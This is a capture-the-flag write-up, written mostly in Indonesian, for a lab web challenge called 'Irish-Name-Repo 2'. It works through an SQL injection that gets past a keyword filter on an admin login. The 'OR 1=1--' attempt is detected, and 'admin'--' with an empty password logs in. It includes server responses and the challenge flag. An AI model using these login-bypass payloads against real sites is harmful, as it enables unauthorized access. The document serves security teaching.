# Irish-Name-Repo 2

> **Description**: Someone has bypassed the login before, and now it's being strengthened. Try to see if you can still login!

## Overview

| Property       | Detail                                                                                 |
| -------------- | -------------------------------------------------------------------------------------- |
| Author         | Xingyang Pan                                                                           |
| Year           | 2019                                                                                   |
| Category       | `Web Exploitation`                                                                     |
| Difficulty     | Medium                                                                                 |
| Challenge link | [Click me](https://learn.cylabacademy.org/library/59?page=1&search=iri&workspace=true) |

## Initial Reconnaissance
Website memiliki halaman `Admin Login` yang meminta `username:password`

![1](./images/Screenshot_2026-12-10_10-31-12.png)

Lalu, saya melakukan SQL Injection sebagai berikut

```text
username=Admin&password='OR 1=1--'
```

Namun, backend mendeteksi payload bahwa adanya indikasi SQL injection

```text
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 03:51:35 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: PHP/8.3.33
Vary: Accept-Encoding
Content-Length: 211
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

<pre>username: &#039;Admin&#039;
password: &#039;OR 1=1--&#039;
SQL query: SELECT * FROM users WHERE name=&#039;&#039;Admin&#039;&#039; AND password=&#039;&#039;OR 1=1--&#039;&#039;
</pre><h1>SQLi detected.</h1>
```

Setelah itu saya mencoba untuk tidak menggunakan payload dengan `Logical Operator` seperti `OR`

```text
username=Admin&password='--'
```

Hasilnya, backend tetap memproses permintaan berikut dan tidak terdeteksi SQLI

```text
HTTP/1.0 500 Internal Server Error
Date: Thu, 10 Dec 2026 03:55:13 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: PHP/8.3.33
Content-Length: 176
Connection: close
Content-Type: text/html; charset=UTF-8

<pre>username: &#039;Admin&#039;
password: &#039;--&#039;
SQL query: SELECT * FROM users WHERE name=&#039;&#039;Admin&#039;&#039; AND password=&#039;&#039;--&#039;&#039;
</pre>
```

## Vulnerability
Letak utama kerentanan dari Website ini adalah backend yang tidak memvalidasi adanya karakter `--`, karakter tersebut dapat digunakan untuk mengabaikan perintah selanjutnya, sehingga meskipun password kosong, query tidak akan mengecek password tersebut

## Exploitation

Login menggunakan kredensial berikut:

```text
username=admin'--&password=
```

Lalu send ke server dan flagnya akan muncul

![2](./images/Screenshot_2026-12-10_11-04-22.png)

**Flag**: academy{m0R3_SQL_plz_69744d2d}